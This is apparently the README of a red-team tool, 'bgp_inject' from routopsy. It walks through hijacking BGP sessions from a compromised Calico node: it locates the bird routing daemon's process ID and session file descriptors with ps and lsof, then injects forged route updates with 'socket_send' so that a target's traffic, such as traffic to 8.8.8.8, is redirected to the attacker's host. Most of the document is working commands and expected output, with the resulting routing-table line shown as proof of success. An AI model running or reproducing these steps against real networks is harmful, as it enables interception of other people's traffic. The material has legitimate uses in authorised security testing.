## Installation

1. `git clone https://github.com/sensepost/routopsy`
2. `cd bgp_inject`
3. `make`

## Usage

The syntax of the command is:

`sudo ./bin/socket_send ip_address_of_host_under_control ip_address_pitm PID FD`

Make sure to compile the source code first. Before we can carry out the attack, we need to determine the process ID of bird. This can be done by running the following command `ps aux | grep bird`. You can expect something along the lines of:

```
root     17137  0.0  0.0   4216   796 ?        Ss   Jul08   0:00 runsv bird6
root     17138  0.0  0.0   4216   716 ?        Ss   Jul08   0:00 runsv bird
root     17489  0.0  0.0    844   700 ?        S    Jul08   0:02 bird -R -s /var/run/calico/bird.ctl -d -c /etc/calico/confd/config/bird.cfg
root     17490  0.0  0.0    736     4 ?        S    Jul08   0:02 bird6 -R -s /var/run/calico/bird6.ctl -d -c /etc/calico/confd/config/bird6.cfg
```  

In this instance the process ID of bird is 17489. Now that we have the process ID, we need to identify the file descriptors. This can be done by running the following command `sudo lsof -p 17489`. You can expect output similar to:  

```
COMMAND   PID USER   FD      TYPE             DEVICE SIZE/OFF   NODE NAME
bird    17489 root  cwd       DIR               0,91     4096 279408 /etc/service/enabled/bird
bird    17489 root  rtd       DIR               0,91     4096 279366 /
bird    17489 root  txt       REG               0,91  3118632 273645 /usr/bin/bird
bird    17489 root  mem       REG                8,2          270881 /etc/localtime (path inode=543398)
bird    17489 root  mem       REG                8,2          273645 /usr/bin/bird (stat: No such file or directory)
bird    17489 root    0u      CHR                1,3      0t0      7 /dev/null
bird    17489 root    1w     FIFO               0,12      0t0  42727 pipe
bird    17489 root    2w     FIFO               0,12      0t0  42727 pipe
bird    17489 root    3u     unix 0xffff8d92b83ef000      0t0  44727 /var/run/calico/bird.ctl type=STREAM
bird    17489 root    4u  netlink                         0t0  44728 ROUTE
bird    17489 root    5u  netlink                         0t0  44729 ROUTE
bird    17489 root    6u  netlink                         0t0  44730 ROUTE
bird    17489 root    7u     IPv4              44731      0t0    TCP *:bgp (LISTEN)
bird    17489 root    8u     IPv4              47163      0t0    TCP 192.168.1.66:57363->192.168.1.65:bgp (ESTABLISHED)
bird    17489 root    9u     IPv4             173092      0t0    TCP 192.168.1.66:bgp->192.168.1.80:44947 (ESTABLISHED)
```  

Take note of the bottom two lines. The file descriptors 8 and 9, indicate that a session has been established between this node and the nodes 192.168.1.65, 192.168.1.80. You will use either 8 or 9, depending on which node you would like to inject update messages to. For example, should you want to have traffic to 8.8.8.8 routed to the node you have compromised you would issue the following command:

`sudo ./bin/socket_send 192.168.1.66 8.8.8.8 17489 9`

Note the first IP address in the above command is the IP address of the host to which you want traffic redirected to, in this case the node which you have control over.

A successful attack would have changed the routing table of the targeted node to include the following line:  

```
8.8.8.8         192.168.1.66    255.255.255.255 UGH   0      0        0 enp0s3
```